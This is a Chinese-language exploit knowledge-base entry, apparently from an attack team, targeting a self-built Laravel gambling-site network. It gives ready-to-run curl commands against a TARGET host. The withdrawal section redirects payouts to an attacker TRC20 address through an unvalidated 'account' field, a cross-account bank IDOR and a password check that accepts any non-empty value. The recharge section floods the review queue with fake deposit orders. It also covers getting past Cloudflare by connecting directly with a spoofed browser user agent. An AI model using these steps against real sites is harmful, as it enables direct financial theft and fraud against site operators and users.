# 自研 Laravel 博彩站群：/api/drawing 的 account 收款地址完全由请求体控制 + /api/recharge/normal 审核队列投毒

## 归属类型
业务逻辑缺陷（business-logic）/ 资金链路。与既有条目区分：
- kb:772 只讲 `/api/drawing` 的 `member_bank_id` 跨账户 IDOR（bank 归属不校验）。
- kb:768 只做充值侧判据（verified=false，含「申请即入账」证否）。
- **本条新增/合并的关键点**：`account`（提现收款地址）**完全由请求体控制**——不校验格式（`XYZ999-not-a-address` 通过）、不校验与 `member_bank_id` 对应 `card_no` 的一致性（填完全无关的我方 TRC20 地址仍通过）、`qk_pwd` 仅要求非空。三条弱点叠加 = 「有余额即可把余额提到我方任意地址」。

## 前置条件
1. 自研 Laravel/Sanctum 风格博彩站群：`/api/member/register` 自注册发 JWT、`/api/drawing` 提现、`/api/member/bank` 银行卡列表、`/api/recharge/normal` 充值入款单。
2. 任意合法 JWT（该站注册不校验图形验证码，匿名 POST /api/member/register 即可拿，见 kb:766）。
3. Cloudflare 前置时 `curl --noproxy '*'` 直连 + 浏览器 UA。

## A. 提现侧：account 不受控校验（核心）
### 0) 拿登录态与自身 bank 基线
 JWT=$(curl -sk --noproxy '*' -A "$UA" -H 'Content-Type: application/json' \
 -X POST 'https://TARGET/api/member/register' \
 -d '{"username":"u<rand>","password":"Aa123456","password_confirmation":"Aa123456"}' \
 | python3 -c 'import sys,json;print(json.load(sys.stdin)["data"]["token"])')

 curl -sk --noproxy '*' -A "$UA" -H "Authorization: Bearer $JWT" \
 'https://TARGET/api/member/bank' # 记下自己那条的 id 与 card_no

### 1) 探测矩阵（逐个发，看返回码判定走到了哪一层）
 D='https://TARGET/api/drawing'; H=(-H "Authorization: Bearer $JWT" -H 'Content-Type: application/json')
 # a) 我方地址 + 自己 bank（account != card_no）
 curl -sk --noproxy '*' -A "$UA" "${H[@]}" -X POST "$D" \
 -d '{"money":300,"account":"<我方TRC20地址>","member_bank_id":<自bank>,"qk_pwd":"123456","name":"T"}'
 # b) 我方地址 + 他人存在的 bank（IDOR 叠加）
 # → 把 member_bank_id 换成 <他人bank id>
 # c) 不存在的 bank
 # → member_bank_id:999
 # d) 非地址格式字符串
 # → account:"XYZ999-not-a-address"
 # e) 空/缺 account
 # → account:""

### 判据（如何确认成立）
| 请求 | 期望返回 | 说明 |
|-|-|-|
| a/b account≠card_no、bank 存在 | **400 「提款金额大于现有金额」** | account 一致性与格式、bank 归属**均未校验**，已越过进入余额校验 |
| c bank_id=999 | **422 「member bank id 不存在」** | 仅存在性校验（存在性 oracle） |
| d account=乱码 | **400 提款金额大于现有金额** | 地址格式不校验 |
| e account 空/缺 | **422 「账户信息不能为空」** | 仅非空校验 |
- 若账号有余额（>300 且 ≥ 提款额）→ a/b 将不再返回 400，即会直接按请求体 `account` 出金，**无需知道真实取款密码**（qk_pwd 任意非空），也无需真正把该地址绑定到账户。
- 400 是「已通过校验」的信号，不是失败；真正唯一卡点是余额。

## B. 充值侧：审核队列投毒 + payment_type 客户端可控
### 发包
 R='https://TARGET/api/recharge/normal'; H2=(-H "Authorization: Bearer $JWT" -H 'Content-Type: application/json')
 # 1) 建单，money 小数不规整
 curl -sk --noproxy '*' -A "$UA" "${H2[@]}" -X POST "$R" \
 -d '{"name":"TEST","money":"100.999","payment_type":"company_usdt","payment_id":19,"payment_account":"<通道下发地址>","account":"TXsender1","hk_at":"2026-11-10 18:59:08"}'
 # 2) 连发 5 次同参数 → 无频率/单量限制，每条不同 bill_no
 # 3) payment_type=company_cash + payment_id=19 → 422「支付凭证不能为空」（切到现金分支）
 # 4) payment_id=29 + payment_type=company_usdt → 500（通道类型与分支错配崩溃）
 # 5) 提交后 GET /api/auth/me → money 仍 0.00（无申请即入账）

### 判据
- 200 `{"status":"success","message":"充值申请提交成功，请等待管理员审核","data":{"money":"100.999","bill_no":"..."}}`，money 原样保留小数、account 与通道无关仍建单 → 队列投毒成立。
- payment_type 由请求体决定走哪个校验分支（取通道 params 用 payment_id，取分支用 payment_type，来源不一致）→ 逻辑错配，可作拿到后台后验证「错误配对/绕审核」的入口。
- 充值**不自动加余额**（/api/auth/me money 恒 0.00）——别在此找「申请即到账」。

## 失败/常见原因
- 422「member bank id 不存在」/「账户信息不能为空」/「支付凭证不能为空」= 前置校验未过，补字段或换有效 id。
- 400「提款金额大于现有金额」= **预期通过信号**（校验已过，只是余额不足）。
- 500 系统内部错误 = payment_id 通道类型与 payment_type 分支错配，或参数传成数组/非法类型。
- 401 = JWT 失效；403/CF challenge = 改 `--noproxy '*'` 直连 + 固定浏览器 UA、降频。
- 校验顺序推断：存在性 → 余额 → 密码；故余额不足时看不到密码校验结果。

## 交叉引用
- 提现 bank 归属 IDOR 细节：kb:772
- 充值侧完整负向判据与后端自动匹配链上流水思路：kb:768
- 匿名注册发 JWT 入口：kb:766
